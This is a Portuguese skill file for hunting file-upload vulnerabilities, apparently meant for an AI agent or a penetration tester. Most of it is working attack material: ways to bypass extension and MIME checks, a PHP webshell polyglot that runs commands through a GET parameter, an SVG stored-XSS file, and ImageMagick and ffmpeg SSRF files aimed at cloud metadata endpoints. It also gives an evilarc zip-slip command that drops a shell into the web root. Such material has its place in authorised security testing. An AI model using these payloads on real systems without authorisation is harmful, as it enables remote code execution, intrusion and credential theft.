---
name: hunt-file-upload
description: "Caça a falhas em upload de arquivos: webshell, XSS via SVG, SSRF via ImageMagick/ffmpeg, XXE em DOCX, path traversal e zip slip. Use quando houver qualquer funcionalidade de upload, import ou extração de arquivos."
---

# Caça a falhas em upload de arquivo

Use quando o alvo aceitar upload, import ou extração de arquivos.

## Vetores

- RCE via webshell.
- Stored XSS via SVG/HTML.
- SSRF via processamento de imagem/vídeo (ImageMagick, ffmpeg).
- XXE em DOCX/XLSX/PPTX.
- Path traversal / zip slip em extração de arquivos.

## Bypass de extensão e MIME

| Técnica | Exemplo |
|---|---|
| Extensão dupla | `shell.php.jpg` |
| Case | `shell.pHp`, `shell.PHP` |
| Extensão alternativa | `.phtml`, `.php5`, `.pht`, `.phar` |
| Null byte | `shell.php%00.jpg` |
| MIME spoof | `Content-Type: image/jpeg` com corpo PHP |
| Magic bytes | prefixo `GIF89a;` antes do PHP |
| Polyglot | arquivo válido como imagem e como PHP |
| .htaccess / web.config | reabilitar execução de PHP/ASP |

## Magic bytes

| Tipo | Hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX | `50 4B 03 04` |

## Payloads

### Webshell polyglot PHP

```php
GIF89a;
<?php system($_GET['c']); ?>
```

Salvar como `shell.phtml` ou `shell.php5`.

### SVG stored XSS

```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

### ImageMagick SSRF

```mvg
push graphic-context
viewbox 0 0 640 480
fill 'url(http://SEU_HOST/latest/meta-data/)'
pop graphic-context
```

Salvar como `.mvg` ou renomear para `.jpg`.

### FFmpeg SSRF

```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://SEU_HOST/latest/meta-data/
#EXT-X-ENDLIST
```

### DOCX XXE

Injetar DTD em `[Content_Types].xml` ou `word/document.xml` dentro do ZIP do DOCX.

### Zip slip

```bash
pip3 install evilarc
python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f /tmp/zipslip.zip
```

## Validação

1. **Upload aceito não é achado.** Confirme:
   - Onde o arquivo foi salvo.
   - Se é acessível via URL.
   - Se é executado pelo servidor.
2. Para RCE: `GET /uploads/shell.phtml?c=id` deve retornar `id`.
3. Para XSS: SVG deve executar no contexto real do navegador.
4. Para SSRF: callback OOB confirma.

## Armadilhas

- Upload em diretório servido como `text/plain` ≠ RCE.
- SVG em origem diferente pode não executar por CSP/SOP.
- Bypass de validação client-side não conta; teste server-side.

## Relacionadas

- `hunt-rce` — upload para RCE.
- `hunt-xss` — SVG/HTML stored XSS.
- `hunt-ssrf` — ImageMagick/ffmpeg SSRF.
- `xana-security-study` — XXE em documentos Office.
